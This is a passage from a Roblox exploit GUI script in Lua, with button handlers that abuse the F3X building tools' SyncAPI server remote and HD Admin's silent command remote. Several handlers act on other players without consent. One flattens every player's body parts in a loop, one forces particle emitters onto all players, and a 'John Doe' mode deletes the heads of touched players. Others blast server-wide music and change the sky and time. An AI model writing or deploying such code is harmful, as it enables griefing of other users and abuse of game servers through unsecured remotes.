			if v.Name == "SyncAPI" then tool = v.Parent end
		end
		for _,v in game.ReplicatedStorage:GetDescendants() do
			if v.Name == "SyncAPI" then tool = v.Parent end
		end
	
		local remote = tool.SyncAPI.ServerEndpoint
		local function _(args)
			remote:InvokeServer(unpack(args))
		end
	
		function CreatePart(cf,parent)
			_( {"CreatePart","Normal",cf,parent} )
		end
		function SetAnchor(b,p)
			_( {"SyncAnchor",{{Part=p,Anchored=b}}} )
		end
		function SetCollision(p,b)
			_( {"SyncCollision",{{Part=p,CanCollide=b}}} )
		end
		function Resize(p,s,cf)
			_( {"SyncResize",{{Part=p,Size=s,CFrame=cf}}} )
		end
		function MovePart(p,cf)
			_( {"SyncMove",{{Part=p,CFrame=cf}}} )
		end
		function AddMesh(p)
			_( {"CreateMeshes",{{Part=p}}} )
		end
		function SetMesh(p,id)
			_( {"SyncMesh",{{Part=p,MeshId="rbxassetid://"..id}}} )
		end
		function MeshResize(p,s)
			_( {"SyncMesh",{{Part=p,Scale=s}}} )
		end
		function SetColor(p,c)
			_( {"SyncColor",{{Part=p,Color=c,UnionColoring=false}}} )
		end
		function SpawnDecal(p,face)
			_( {"CreateTextures",{{Part=p,Face=face,TextureType="Decal"}}} )
		end
		function AddDecal(p,id,face)
			_( {"SyncTexture",{{Part=p,Face=face,TextureType="Decal",Texture="rbxassetid://"..id}}} )
		end
		function DestroyPart(p)
			_( {"Remove",{p}} )
		end
	
		local cloud
	
		local function CreateCloud()
			local head = char:WaitForChild("Head")
			local cf = head.CFrame + Vector3.new(0,6,0)
			CreatePart(cf,workspace)
	
			task.wait(0.15)
	
			for _,v in workspace:GetChildren() do
				if v:IsA("BasePart") and (v.Position - cf.Position).Magnitude < 1 then
					cloud = v
					SetAnchor(true,v)
					SetCollision(v,false)
					SetColor(v,BrickColor.new(333).Color)
					AddMesh(v)
					SetMesh(v,"111820358")
					MeshResize(v,Vector3.new(8,8,8))
					break
				end
			end
		end
	
		CreateCloud()
	
		RunService.RenderStepped:Connect(function()
			if cloud and char:FindFirstChild("Head") then
				MovePart(cloud,char.Head.CFrame + Vector3.new(0,6,0))
			end
		end)
	
		local RunService = game:GetService("RunService")
		local debris = {}
	
		task.spawn(function()
			while task.wait(0.05) do
				if not cloud then continue end
	
				for j = 1,2 do  -- Generar dos gotas por iteración
					local offset = Vector3.new(
						math.random(-1,1),
						-1,
						math.random(-1,1)
					)
	
					local spawnCF = cloud.CFrame + offset
					CreatePart(spawnCF, workspace)
					task.wait(0.01)
	
					for _, p in workspace:GetChildren() do
						if p:IsA("BasePart") 
							and (p.Position - spawnCF.Position).Magnitude < 0.5 then
	
							SetAnchor(true, p)
							SetCollision(p, false)
							Resize(p, Vector3.new(1.2,1.2,0.2), p.CFrame)
	
							SpawnDecal(p, Enum.NormalId.Front)
							AddDecal(p, "331959655", Enum.NormalId.Front)
							SpawnDecal(p, Enum.NormalId.Back)
							AddDecal(p, "331959655", Enum.NormalId.Back)
	
							local relativeOffset = p.Position - cloud.Position
	
	
							debris[p] = {lastPos = p.Position, timer = 0}
	
							-- Movimiento descendente que sigue la nube
							task.spawn(function()
								for i = 1, 25 do
									if cloud then
										MovePart(p, cloud.CFrame + relativeOffset - Vector3.new(0, 0.6*i, 0))
									end
									task.wait(0.03)
								end
								DestroyPart(p)
								debris[p] = nil
							end)
	
							break
						end
					end
				end
			end
		end)
	
		RunService.RenderStepped:Connect(function(delta)
			for part, info in pairs(debris) do
				if part and part.Parent then
					if (part.Position - info.lastPos).Magnitude < 0.01 then
						info.timer = info.timer + delta
						if info.timer >= 0.9 then
							DestroyPart(part)
							debris[part] = nil
						end
					else
						info.timer = 0
						info.lastPos = part.Position
					end
				else
					debris[part] = nil
				end
			end
		end)
	
	end)
end;
task.spawn(C_6b);
-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
local function C_6e()
local script = G2L["6e"];
	script.Parent.MouseButton1Click:Connect(function()
		--by zl0ew
		local Players = game:GetService("Players")
		local LocalPlayer = Players.LocalPlayer
	
		local function getF3XRemote()
			local tool
			if LocalPlayer.Character then tool = LocalPlayer.Character:FindFirstChild("Building Tools+") end
			if not tool and LocalPlayer:FindFirstChild("Backpack") then tool = LocalPlayer.Backpack:FindFirstChild("Building Tools+") end
			if not tool then for _, v in ipairs(LocalPlayer:GetDescendants()) do if v.Name == "SyncAPI" then tool = v.Parent break end end end
			if not tool then for _, v in ipairs(game.ReplicatedStorage:GetDescendants()) do if v.Name == "SyncAPI" then tool = v.Parent break end end end
			if tool then return tool:FindFirstChild("SyncAPI") and tool.SyncAPI:FindFirstChild("ServerEndpoint") end
			return nil
		end
	
		local remote = getF3XRemote()
		if not remote then return end
	
		local function _(args) pcall(function() remote:InvokeServer(unpack(args)) end) end
		local function CreateMesh(part) _({"CreateMeshes", {{["Part"] = part}}}) end
		local function SetMeshType(part, meshType) _({"SyncMesh", {{["Part"] = part, ["MeshType"] = meshType}}}) end
		local function MeshScale(part, scale) _({"SyncMesh", {{["Part"] = part, ["Scale"] = scale}}}) end
	
		local bodyParts = {"Head", "Torso", "Left Arm", "Right Arm", "Left Leg", "Right Leg", "UpperTorso", "LowerTorso", "LeftUpperArm", "LeftLowerArm", "RightUpperArm", "RightLowerArm", "LeftUpperLeg", "LeftLowerLeg", "RightUpperLeg", "RightLowerLeg"}
		local processed = {}
	
		local function flattenCharacter(char)
			if not char then return end
	
			for _, partName in ipairs(bodyParts) do
				local part = char:FindFirstChild(partName)
				if part and not processed[part] then
					processed[part] = true
					task.spawn(function()
						pcall(function()
							local mesh = part:FindFirstChildOfClass("SpecialMesh") or part:FindFirstChildOfClass("Mesh")
							if mesh then
								MeshScale(part, Vector3.new(1, 1, 0.01))
							else
								CreateMesh(part)
								task.wait(0.02)
								SetMeshType(part, "Brick")
								task.wait(0.02)
								MeshScale(part, Vector3.new(1, 1, 0.01))
							end
						end)
					end)
				end
			end
	
			for _, obj in ipairs(char:GetChildren()) do
				if obj:IsA("Accessory") or obj.Name == "Hat" then
					local handle = obj:FindFirstChild("Handle")
					if handle and not processed[handle] then
						processed[handle] = true
						task.spawn(function()
							pcall(function()
								local mesh = handle:FindFirstChildOfClass("SpecialMesh") or handle:FindFirstChildOfClass("Mesh")
								if mesh then
									MeshScale(handle, Vector3.new(1, 1, 0.01))
								else
									CreateMesh(handle)
									task.wait(0.02)
									SetMeshType(handle, "Brick")
									task.wait(0.02)
									MeshScale(handle, Vector3.new(1, 1, 0.01))
								end
							end)
						end)
					end
				end
			end
		end
	
		task.spawn(function()
			while true do
				for _, plr in ipairs(Players:GetPlayers()) do
					if plr.Character then
						task.spawn(flattenCharacter, plr.Character)
					end
				end
				task.wait(0.1)
			end
		end)
	end)
end;
task.spawn(C_6e);
-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
local function C_71()
local script = G2L["71"];
	script.Parent.MouseButton1Click:Connect(function()
		--by zl0ew
		local Players = game:GetService("Players")
		local LocalPlayer = Players.LocalPlayer
	
		local PARTICLE_HEAD = "8979672"
		local PARTICLE_TORSO = "176067516"
		local PARTICLE_ARM = "179012130"
	
		local function getF3XRemote()
			local tool
			if LocalPlayer.Character then
				tool = LocalPlayer.Character:FindFirstChild("Building Tools+")
			end
			if not tool and LocalPlayer:FindFirstChild("Backpack") then
				tool = LocalPlayer.Backpack:FindFirstChild("Building Tools+")
			end
			if not tool then
				for _, v in ipairs(LocalPlayer:GetDescendants()) do
					if v.Name == "SyncAPI" then tool = v.Parent break end
				end
			end
			if not tool then
				for _, v in ipairs(game.ReplicatedStorage:GetDescendants()) do
					if v.Name == "SyncAPI" then tool = v.Parent break end
				end
			end
			if tool then
				return tool:FindFirstChild("SyncAPI") and tool.SyncAPI:FindFirstChild("ServerEndpoint")
			end
			return nil
		end
	
		local remote = getF3XRemote()
		if not remote then return end
	
		local function _(args) pcall(function() remote:InvokeServer(unpack(args)) end) end
		local function SpawnParticle(part) _({"CreateDecorations", {{["Part"] = part, ["DecorationType"] = "ParticleEmitter"}}}) end
	
		local function SyncParticle(part, tex) 
			_({"SyncDecorate", {{
				["Part"] = part,
				["DecorationType"] = "ParticleEmitter",
				["Texture"] = "rbxassetid://" .. tex,
				["Size"] = "1", 
				["Speed"] = 5,
				["Rate"] = 50,
				["Lifetime"] = 999999,
				["SpreadAngle"] = 50,
				["LightEmission"] = 1,
				["LightInfluence"] = 0
			}}}) 
		end
	
		local function removeExisting(part)
			for _, v in ipairs(part:GetChildren()) do
				if v:IsA("ParticleEmitter") then
					v:Destroy()
				end
			end
		end
	
		local processed = {}
	
		local function applyParticles(plr)
			if not plr.Character then return end
			if processed[plr] then return end
	
			local char = plr.Character
			local head = char:FindFirstChild("Head")
			local torso = char:FindFirstChild("Torso") or char:FindFirstChild("UpperTorso")
			local leftArm = char:FindFirstChild("Left Arm") or char:FindFirstChild("LeftUpperArm")
			local rightArm = char:FindFirstChild("Right Arm") or char:FindFirstChild("RightUpperArm")
	
			processed[plr] = true
	
			if head then
				task.spawn(function()
					removeExisting(head)
					SpawnParticle(head)
					task.wait(0.05)
					SyncParticle(head, PARTICLE_HEAD)
				end)
			end
	
			if torso then
				task.spawn(function()
					removeExisting(torso)
					SpawnParticle(torso)
					task.wait(0.05)
					SyncParticle(torso, PARTICLE_TORSO)
				end)
			end
	
			if leftArm then
				task.spawn(function()
					removeExisting(leftArm)
					SpawnParticle(leftArm)
					task.wait(0.05)
					SyncParticle(leftArm, PARTICLE_ARM)
				end)
			end
	
			if rightArm then
				task.spawn(function()
					removeExisting(rightArm)
					SpawnParticle(rightArm)
					task.wait(0.05)
					SyncParticle(rightArm, PARTICLE_ARM)
				end)
			end
		end
	
		local function handlePlayer(plr)
			applyParticles(plr)
	
			plr.CharacterAdded:Connect(function()
				processed[plr] = nil
				task.wait(1)
				applyParticles(plr)
			end)
		end
	
		for _, plr in ipairs(Players:GetPlayers()) do
			handlePlayer(plr)
		end
	
		Players.PlayerAdded:Connect(handlePlayer)
	
		Players.PlayerRemoving:Connect(function(plr)
			processed[plr] = nil
		end)
	end)
end;
task.spawn(C_71);
-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
local function C_74()
local script = G2L["74"];
	script.Parent.MouseButton1Click:Connect(function()
		
		--MADE BY ROADBLOCKING MOST PROB/ROADBLOCKS
		--NOT BY ME
		
	local assetId = script.Parent.Parent.TextBox.Text
	
	local ReplicatedStorage = game:GetService("ReplicatedStorage")
	local rq = ReplicatedStorage:WaitForChild("HDAdminHDClient").Signals.RequestCommandSilent
	local player = game.Players.LocalPlayer
	local char = player.Character or player.CharacterAdded:Wait()
	
	local tool
	for _, v in player:GetDescendants() do
		if v.Name == "SyncAPI" then
			tool = v.Parent
			break
		end
	end
	if not tool then
		for _, v in game.ReplicatedStorage:GetDescendants() do
			if v.Name == "SyncAPI" then
				tool = v.Parent
				break
			end
		end
	end
	if not tool then warn("Tool not found") return end
	
	local remote = tool.SyncAPI.ServerEndpoint
	local function _(args)
		remote:InvokeServer(unpack(args))
	end
	
	local function CreatePart(cf, parent)
		local args = { [1] = "CreatePart", [2] = "Normal", [3] = cf, [4] = parent }
		_(args)
	end
	
	local function AddMesh(part)
		local args = { [1] = "CreateMeshes", [2] = { [1] = { ["Part"] = part } } }
		_(args)
	end
	
	local function SetMesh(part, meshid)
		local args = { [1] = "SyncMesh", [2] = { [1] = { ["Part"] = part, ["MeshId"] = "rbxassetid://" .. meshid } } }
		_(args)
	end
	
	local function SetTexture(part, texid)
		local args = { [1] = "SyncMesh", [2] = { [1] = { ["Part"] = part, ["TextureId"] = "rbxassetid://" .. texid } } }
		_(args)
	end
	
	local function MeshResize(part, size)
		local args = { [1] = "SyncMesh", [2] = { [1] = { ["Part"] = part, ["Scale"] = size } } }
		_(args)
	end
	
	local function MeshColor(part, color)
		local args = { [1] = "SyncMesh", [2] = { [1] = { ["Part"] = part, ["VertexColor"] = color } } }
		_(args)
	end
	
	local function SetName(part, stringg)
		local args = { [1] = "SetName", [2] = { [1] = part }, [3] = stringg }
		_(args)
	end
	
	local function SetLocked(part, boolean)
		local args = { [1] = "SetLocked", [2] = { [1] = part }, [3] = boolean }
		_(args)
	end
	
	local function Sky(id)
		local e = char.HumanoidRootPart.CFrame.x
		local f = char.HumanoidRootPart.CFrame.y
		local g = char.HumanoidRootPart.CFrame.z
		local mhm = CFrame.new(math.floor(e), math.floor(f), math.floor(g)) + Vector3.new(0, -5, 0)
	
		local v = remote:InvokeServer("CreatePart", "Normal", mhm, workspace.Terrain)
	
		task.defer(function() rq:InvokeServer(";unfog ;fogcolor black ;time") end)
		task.defer(function() SetName(v, "Sky") end)
		task.defer(function() AddMesh(v) end)
		task.defer(function() SetMesh(v, "111891702759441") end)
		task.defer(function() SetTexture(v, id) end)
		task.defer(function() MeshResize(v, Vector3.new(6000, 6000, 6000)) end)
		task.defer(function() MeshColor(v, Vector3.new(7, 7, 7)) end)
		task.defer(function() SetLocked(v, true) end)
	end
	
	Sky(assetId)
	end)
end;
task.spawn(C_74);
-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
local function C_79()
local script = G2L["79"];
	script.Parent.MouseButton1Click:Connect(function()
		--nexilius made this, credits to him!
	
		local player = game.Players.LocalPlayer
		local char = player.Character or player.CharacterAdded:Wait()
		local humanoid = char:WaitForChild("Humanoid")
		local animation = Instance.new("Animation")
	
		animation.AnimationId = "rbxassetid://27432686"
	
		local animTrack1 = humanoid:LoadAnimation(animation)
		animTrack1.Priority = Enum.AnimationPriority.Idle
	
		animTrack1:Play()
		animTrack1:AdjustSpeed(0)
	
		local animation = Instance.new("Animation")
		animation.AnimationId = "rbxassetid://183695923"
	
		local animTrack = humanoid:LoadAnimation(animation)
		animTrack.Priority = Enum.AnimationPriority.Idle
		animTrack.Looped = true
	
		local walking = false
	
		humanoid.Running:Connect(function(speed)
			walking = speed > 1
	
			if walking and not animTrack.IsPlaying then
				animTrack:Play()
				animTrack1:Stop()
			end
	
			if not walking and animTrack.IsPlaying then
				animTrack:Stop()
				animTrack1:Play()
				animTrack1:AdjustSpeed(0)
			end
		end)
	
		spawn(function()
			while true do
				if walking then
					animTrack:AdjustSpeed(3)
					wait(0.3)
					animTrack:AdjustSpeed(-3)
					wait(0.3)
				else
					wait(0.1)
				end
			end
		end)
	
	end)
end;
task.spawn(C_79);
-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
local function C_7b()
local script = G2L["7b"];
	script.Parent.MouseButton1Click:Connect(function()
		--MADE BY R04DBLOCKS OR WHATEVER
		--AKA ROADBLOCKS
		--fun fact i actually did this ver of headshake
	
		local Players = game:GetService("Players")
		local RunService = game:GetService("RunService")
	
		local player = Players.LocalPlayer
		local char = player.Character or player.CharacterAdded:Wait()
	
		local tool
		for _, v in ipairs(player:GetDescendants()) do
			if v.Name == "SyncAPI" then
				tool = v.Parent
				break
			end
		end
	
		if not tool then
			for _, v in ipairs(game.ReplicatedStorage:GetDescendants()) do
				if v.Name == "SyncAPI" then
					tool = v.Parent
					break
				end
			end
		end
	
		if not tool then return end
	
		local remote = tool.SyncAPI.ServerEndpoint
	
		local head = char:WaitForChild("Head")
		local headMesh = head:FindFirstChildWhichIsA("SpecialMesh")
		if not headMesh then return end
	
		local hats = {}
		for _, acc in ipairs(char:GetChildren()) do
			if acc:IsA("Accessory") and acc:FindFirstChild("Handle") then
				local mesh = acc.Handle:FindFirstChildWhichIsA("SpecialMesh")
				if mesh then
					table.insert(hats, {Part = acc.Handle, MeshId = mesh.MeshId})
				end
			end
		end
	
		local t = 0
	
		RunService.RenderStepped:Connect(function(dt)
			t += dt * 6
			local offset = math.sin(t) * 0.7
	
			local partsToSync = {
				{Part = head, MeshId = headMesh.MeshId, Offset = Vector3.new(offset, 0, 0)}
			}
	
			for _, h in ipairs(hats) do
				table.insert(partsToSync, {Part = h.Part, MeshId = h.MeshId, Offset = Vector3.new(offset, 0, 0)})
			end
	
			remote:InvokeServer("SyncMesh", partsToSync)
		end)
	
	end)
end;
task.spawn(C_7b);
-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
local function C_7d()
local script = G2L["7d"];
	script.Parent.MouseButton1Click:Connect(function()
		--made by 1sword1
		local player = game.Players.LocalPlayer
		local char = player.Character
		local tool
		for i,v in player:GetDescendants() do
			if v.Name == "SyncAPI" and v.Parent:FindFirstChild("Tools") and not v.Parent:FindFirstChild("Tools"):FindFirstChild("Marketplace") then
				tool = v.Parent
			end
		end
		if tool == nil then
			for i,v in player:GetDescendants() do
				if v.Name == "SyncAPI" then
					tool = v.Parent
				end
			end
		end
		remote = tool.SyncAPI.ServerEndpoint
		function _(args)
			return remote:InvokeServer(unpack(args))
		end
		local function CreatePart(cf,parent)
			local args = {
				[1] = "CreatePart",
				[2] = "Normal",
				[3] = cf,
				[4] = parent
			}
			return _(args)
		end
		function MovePart(part,cf)
			task.defer(function()
				local args = {
					[1] = "SyncMove",
					[2] = {
						[1] = {
							["Part"] = part,
							["CFrame"] = cf
						}
					}
				}
				_(args)
			end)
		end
		function Resize(part,size,cf)
			local args = {
				[1] = "SyncResize",
				[2] = {
					[1] = {
						["Part"] = part,
						["CFrame"] = cf,
						["Size"] = size
					}
				}
			}
			_(args)
		end
		function AddMesh(part)
			local args = {
				[1] = "CreateMeshes",
				[2] = {
					[1] = {
						["Part"] = part
					}
				}
			}
			_(args)
		end
	
		local function SetMesh(part,meshid,size)
			local args = {
				[1] = "SyncMesh",
				[2] = {
					[1] = {
						["Part"] = part,
						["MeshId"] = "rbxassetid://"..meshid,
						["Scale"] = size
					}
				}
			}
			_(args)
		end
		local function SetName(part, stringg)
			local args = {
				[1] = "SetName",
				[2] = {
					[1] = part
				},
				[3] = stringg
			}
	
			_(args)
		end
		function SetLocked(part,boolean)
			local args = {
				[1] = "SetLocked",
				[2] = {
					[1] = part
				},
				[3] = boolean
			}
			_(args)
		end
		function Color(part,color)
			local args = {
				[1] = "SyncColor",
				[2] = {
					[1] = {
						["Part"] = part,
						["Color"] = color,
						["UnionColoring"] = false
					}
				}
			}
			_(args)
		end
	
		local player = game.Players.LocalPlayer
		local char = player.Character or player.CharacterAdded:Wait()
		local humanrFr = char:WaitForChild("HumanoidRootPart")
	
	
		local cf = humanrFr.CFrame * CFrame.new(0, -4, 0)
	
		local pad = remote:InvokeServer("CreatePart", "Normal", CFrame.new(10000,10000,10000), workspace)
	
		AddMesh(pad)
		SetMesh(pad,9095618661,Vector3.new(4, 0.5, 4))
	
		Color(pad, Color3.fromRGB(170, 0, 170))
	
		Resize(pad, Vector3.new(16, 1, 16), cf)
	
		while wait() do
			if pad and humanrFr then
				local newCF = humanrFr.CFrame * CFrame.new(0, -4, 0)
				MovePart(pad, newCF)
			end
		end
	
	end)
end;
task.spawn(C_7d);
-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
local function C_7f()
local script = G2L["7f"];
	script.Parent.MouseButton1Click:Connect(function()
		--fixed by deepseek
		--[[
		WARNING: Heads up! This script has not been verified by ScriptBlox. Use at your own risk!
	]]
	
		-- PC & Mobile input support
		local UserInputService = game:GetService("UserInputService")
		local Players = game:GetService("Players")
		local ReplicatedStorage = game:GetService("ReplicatedStorage")
		local RunService = game:GetService("RunService")
	
		local player = Players.LocalPlayer
		local char = player.Character or player.CharacterAdded:Wait()
		local humanoid = char:FindFirstChildOfClass("Humanoid")
	
		-- Find SyncAPI tool
		local tool
		for _, v in ipairs(player:GetDescendants()) do
			if v.Name == "SyncAPI" then
				tool = v.Parent
				break
			end
		end
		if not tool then
			for _, v in ipairs(ReplicatedStorage:GetDescendants()) do
				if v.Name == "SyncAPI" then
					tool = v.Parent
					break
				end
			end
		end
	
		local remote = tool.SyncAPI.ServerEndpoint
		local function _(args)
			remote:InvokeServer(unpack(args))
		end
	
		local blak = Color3.new(0, 0, 0)
	
		local function Color(part, color)
			_( {
				"SyncColor",
				{
					{
						Part = part,
						Color = color,
						UnionColoring = false
					}
				}
			})
		end
	
		local function DestroyPart(part)
			_( {
				"Remove",
				{ part }
			})
		end
	
		local function MoveVector(part, vector)
			_( {
				"SyncMesh",
				{
					{
						Part = part,
						Offset = vector
					}
				}
			})
		end
	
		local function AddMesh(part)
			_( {
				"CreateMeshes",
				{
					{ Part = part }
				}
			})
		end
	
		local function SetMesh(part, meshid)
			_( {
				"SyncMesh",
				{
					{
						Part = part,
						MeshId = "rbxassetid://" .. meshid
					}
				}
			})
		end
	
		local function SetTrans(part, int)
			_( {
				"SyncMaterial",
				{
					{
						Part = part,
						Transparency = int
					}
				}
			})
		end
	
		local function applyDecorationToPart(part)
			local argsCreate = {
				"CreateDecorations",
				{
					{
						Part = part,
						DecorationType = "Fire"
					}
				}
			}
			local argsSync = {
				"SyncDecorate",
				{
					{
						Part = part,
						DecorationType = "Fire",
						Size = 3,
						Heat = 25,
						Color = Color3.fromRGB(255, 0, 0),
						SecondaryColor = Color3.fromRGB(255, 0, 0)
					}
				}
			}
			_(argsCreate)
			_(argsSync)
		end
	
		local function eyePart(part)
			local argsCreate = {
				"CreateDecorations",
				{
					{
						Part = part,
						DecorationType = "Fire"
					}
				}
			}
			local argsSync = {
				"SyncDecorate",
				{
					{
						Part = part,
						DecorationType = "Fire",
						Size = 1,
						Heat = 12,
						Color = Color3.fromRGB(155, 0, 0),
						SecondaryColor = Color3.fromRGB(255, 0, 0)
					}
				}
			}
			_(argsCreate)
			_(argsSync)
		end
	
		local RequestCommand = ReplicatedStorage:WaitForChild("HDAdminHDClient").Signals.RequestCommandSilent
	
		-- Kill effect
		local function thekille(target)
			if target and target.Character then
				for _, v in ipairs(target.Character:GetDescendants()) do
					if v:IsA("BasePart") then
						RequestCommand:InvokeServer(";paint " .. target.Name .. " black")
						task.spawn(Color, v, blak)
						for i = 0.1, 1, 0.1 do
							task.wait(0.5)
							task.spawn(SetTrans, v, i)
						end
						task.wait(3)
						task.spawn(DestroyPart, v)
					end
				end
			end
		end
	
		task.wait(0.1)
	
		local kill = Instance.new("Sound", char)
		kill.SoundId = "rbxassetid://28144425"
		kill.Pitch = 0.6
		kill.Volume = 3
	
		local at = kill:Clone()
		at.SoundId = "rbxassetid://82500396906354"
		at.Parent = char
		at.Volume = 0.5
	
		-- Build the "John Doe" character
		RequestCommand:InvokeServer(";titlebk me ᴊᴏʜɴ ᴅᴏᴇ")
		RequestCommand:InvokeServer(";removeaccessories")
		task.wait(1.5)
		RequestCommand:InvokeServer(";hat me 18196403126")
		task.wait(0.6)
		RequestCommand:InvokeServer(";shirt me 100276101149100")
		task.wait(0.9)
		RequestCommand:InvokeServer(";pants me 109662040845019")
		task.wait(0.5)
		RequestCommand:InvokeServer(";head me 0")
		task.wait(0.7)
		RequestCommand:InvokeServer(";face me 144075659")
		task.wait(0.3)
	
		local eye = char:FindFirstChild("Accessory (JohnEye)").Handle
		local arm = char:FindFirstChild("Right Arm")
		local tor = char:FindFirstChild("Torso")
		local ar2 = char:FindFirstChild("Left Arm")
		local RLeg = char:FindFirstChild("Right Leg")
		local head = char:FindFirstChild("Head")
		local LLeg = char:FindFirstChild("Left Leg")
	
		task.spawn(function() applyDecorationToPart(arm) end)
		task.spawn(function() applyDecorationToPart(ar2) end)
		task.spawn(function() eyePart(eye) end)
	
		RequestCommand:InvokeServer(";music 17717379222 ;pitch 0.2 ;volume inf")
	
		task.spawn(function() Color(arm, Color3.fromRGB(0, 0, 0)) end)
		task.spawn(function() Color(ar2, Color3.fromRGB(252, 255, 150)) end)
		task.spawn(function() Color(head, Color3.fromRGB(252, 255, 150)) end)
		task.spawn(function() Color(tor, Color3.fromRGB(255, 255, 0)) end)
		task.spawn(function() Color(RLeg, Color3.fromRGB(0, 200, 255)) end)
		task.spawn(function() Color(LLeg, Color3.fromRGB(0, 200, 255)) end)
		task.spawn(function() AddMesh(arm) end)
		task.spawn(function() SetMesh(arm, "94818190090394") end)
		task.spawn(function() MoveVector(arm, Vector3.new(0.37, -0.6, 0)) end)
	
		-- Attack logic
		local isDead = false
		humanoid.Died:Connect(function()
			isDead = true
		end)
	
		local animator = humanoid:FindFirstChildOfClass("Animator")
		local attackAnim = Instance.new("Animation")
		attackAnim.AnimationId = "rbxassetid://186934658"
		local attackTrack = animator:LoadAnimation(attackAnim)
	
		local function attack()
			attackTrack:Play()
			local hitPlayer = nil
			local touchedConnection
	
			local function onTouch(other)
				local otherPlayer = Players:GetPlayerFromCharacter(other.Parent)
				if otherPlayer and otherPlayer ~= player then
					hitPlayer = otherPlayer
				end
			end
	
			touchedConnection = arm.Touched:Connect(onTouch)
			task.wait(0.5)
			if touchedConnection then
				touchedConnection:Disconnect()
			end
	
			if hitPlayer then
				local d = at:Clone()
				d:Play()
				d.Parent = char
				task.spawn(function()
					task.wait(5)
					d:Destroy()
				end)
				task.spawn(DestroyPart, hitPlayer.Character.Head)
			else
				local d = kill:Clone()
				d:Play()
				d.Parent = char
				task.wait(5)
				d:Destroy()
			end
		end
	
		-- ===================== PC & MOBILE INPUT =====================
		-- Mouse click (PC)
		UserInputService.InputBegan:Connect(function(input, gameProcessed)
			if gameProcessed then return end
			if isDead then return end
			if input.UserInputType == Enum.UserInputType.MouseButton1
				or input.UserInputType == Enum.UserInputType.Touch then
				attack()
			end
		end)
	
		-- Touch tap (Mobile)
		UserInputService.TouchTap:Connect(function(input, gameProcessed)
			if gameProcessed then return end
			if isDead then return end
			attack()
		end)
		-- =============================================================
	
		-- Trail effect
		local function fire(part)
			_( {
				"CreateDecorations",
				{
					{
						Part = part,
						DecorationType = "Fire"
					}
				}
			})
			_( {
				"SyncDecorate",
				{
					{
						Part = part,
						DecorationType = "Fire",
						Size = 10,
						Heat = 0,
						Color = Color3.fromRGB(255, 0, 0),
						SecondaryColor = Color3.fromRGB(255, 0, 0)
					}
				}
			})
		end
	
		local function delete(part)
			_( {
				"Remove",
				{ part }
			})
		end
	
		local function setcollision(part, booleana)
			_( {
				"SyncCollision",
				{
					{
						Part = part,
						CanCollide = booleana
					}
				}
			})
		end
	
		local function syncmaterial(part, mate)
			_( {
				"SyncMaterial",
				{
					{
						Part = part,
						Material = mate
					}
				}
			})
		end
	
		local function resize(part, size, cf)
			_( {
				"SyncResize",
				{
					{
						Part = part,
						CFrame = cf,
						Size = size
					}
				}
			})
		end
	
		-- Particle effect function
		local function BurningEff(part)
			local eff1 = Instance.new("ParticleEmitter", part)
			eff1.Size = NumberSequence.new(.1)
			eff1.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0,0),NumberSequenceKeypoint.new(.2,0),NumberSequenceKeypoint.new(1,1)})
			eff1.LightEmission = 1
			eff1.Lifetime = NumberRange.new(1)
			eff1.Speed = NumberRange.new(0)
			eff1.Rate = 100
			eff1.Texture = "rbxassetid://347504241"
			eff1.Acceleration = Vector3.new(0,10,0)
			eff1.Color = ColorSequence.new(Color3.new(1,0,0))
	
			local eff2 = Instance.new("ParticleEmitter", part)
			eff2.Size = NumberSequence.new(.1)
			eff2.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0,0),NumberSequenceKeypoint.new(.2,0),NumberSequenceKeypoint.new(1,1)})
			eff2.LightEmission = 1
			eff2.Lifetime = NumberRange.new(1)
			eff2.Speed = NumberRange.new(0)
			eff2.Rate = 100
			eff2.Texture = "rbxassetid://347504259"
			eff2.Acceleration = Vector3.new(0,10,0)
			eff2.Color = ColorSequence.new(Color3.new(1,0,0))
	
			local eff3 = Instance.new("ParticleEmitter", part)
			eff3.Size = NumberSequence.new(1)
			eff3.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0,0),NumberSequenceKeypoint.new(1,1)})
			eff3.LightEmission = 1
			eff3.Lifetime = NumberRange.new(1)
			eff3.Speed = NumberRange.new(0)
			eff3.Rate = 100
			eff3.Texture = "rbxasset://textures/particles/fire_main.dds"
			eff3.Acceleration = Vector3.new(0,10,0)
			eff3.Color = ColorSequence.new(Color3.new(1,0,0))
		end
	
		task.spawn(function()
			while task.wait(0.02) do
				task.spawn(function()
					local hrp = char.HumanoidRootPart
					local pos = hrp.CFrame * CFrame.new(0, -3, 0)
					local trail = remote:InvokeServer("CreatePart", "Normal", CFrame.new(0, 0, 0), char)
					task.spawn(function() setcollision(trail, false) end)
					task.spawn(function() syncmaterial(trail, Enum.Material.Granite) end)
					task.spawn(function() Color(trail, Color3.new(0, 0, 0)) end)
					task.spawn(function() resize(trail, Vector3.new(10, 0, 10), pos) end)
					task.spawn(function() fire(trail) end)
					BurningEff(trail)
					task.wait(1)
					delete(trail)
				end)
			end
		end)
	
		-- Sky function
		local function Sky(id)
			local buildingTools = nil
			for _, item in ipairs(char:GetChildren()) do
				if item:IsA("Tool") and item:FindFirstChild("SyncAPI") then
					buildingTools = item
					break
				end
			end
			if not buildingTools then
				for _, item in ipairs(player.Backpack:GetChildren()) do
					if item:IsA("Tool") and item:FindFirstChild("SyncAPI") then
						buildingTools = item
						break
					end
				end
			end
			if not buildingTools then
				warn("btools not found")
				return
			end
	
			local serverEndpoint = buildingTools.SyncAPI:FindFirstChild("ServerEndpoint")
			if not serverEndpoint then
				warn("server endpoint not found")
				return
			end
	
			local skyInstance = workspace.Terrain:FindFirstChild("Sky") or workspace:FindFirstChild("Sky")
			if skyInstance then
				task.spawn(DestroyPart, skyInstance)
			end
	
			local e = char.HumanoidRootPart.CFrame.x
			local f = char.HumanoidRootPart.CFrame.y
			local g = char.HumanoidRootPart.CFrame.z
			local mhm = CFrame.new(math.floor(e), math.floor(f), math.floor(g)) + Vector3.new(0, -5, 0)
	
			local v = remote:InvokeServer("CreatePart", "Normal", mhm, char)
			task.spawn(function() _( {"SetName", {v}, "johnbeep"} ) end)
			task.spawn(function() AddMesh(v) end)
			task.spawn(function() RequestCommand:InvokeServer(";time 0") end)
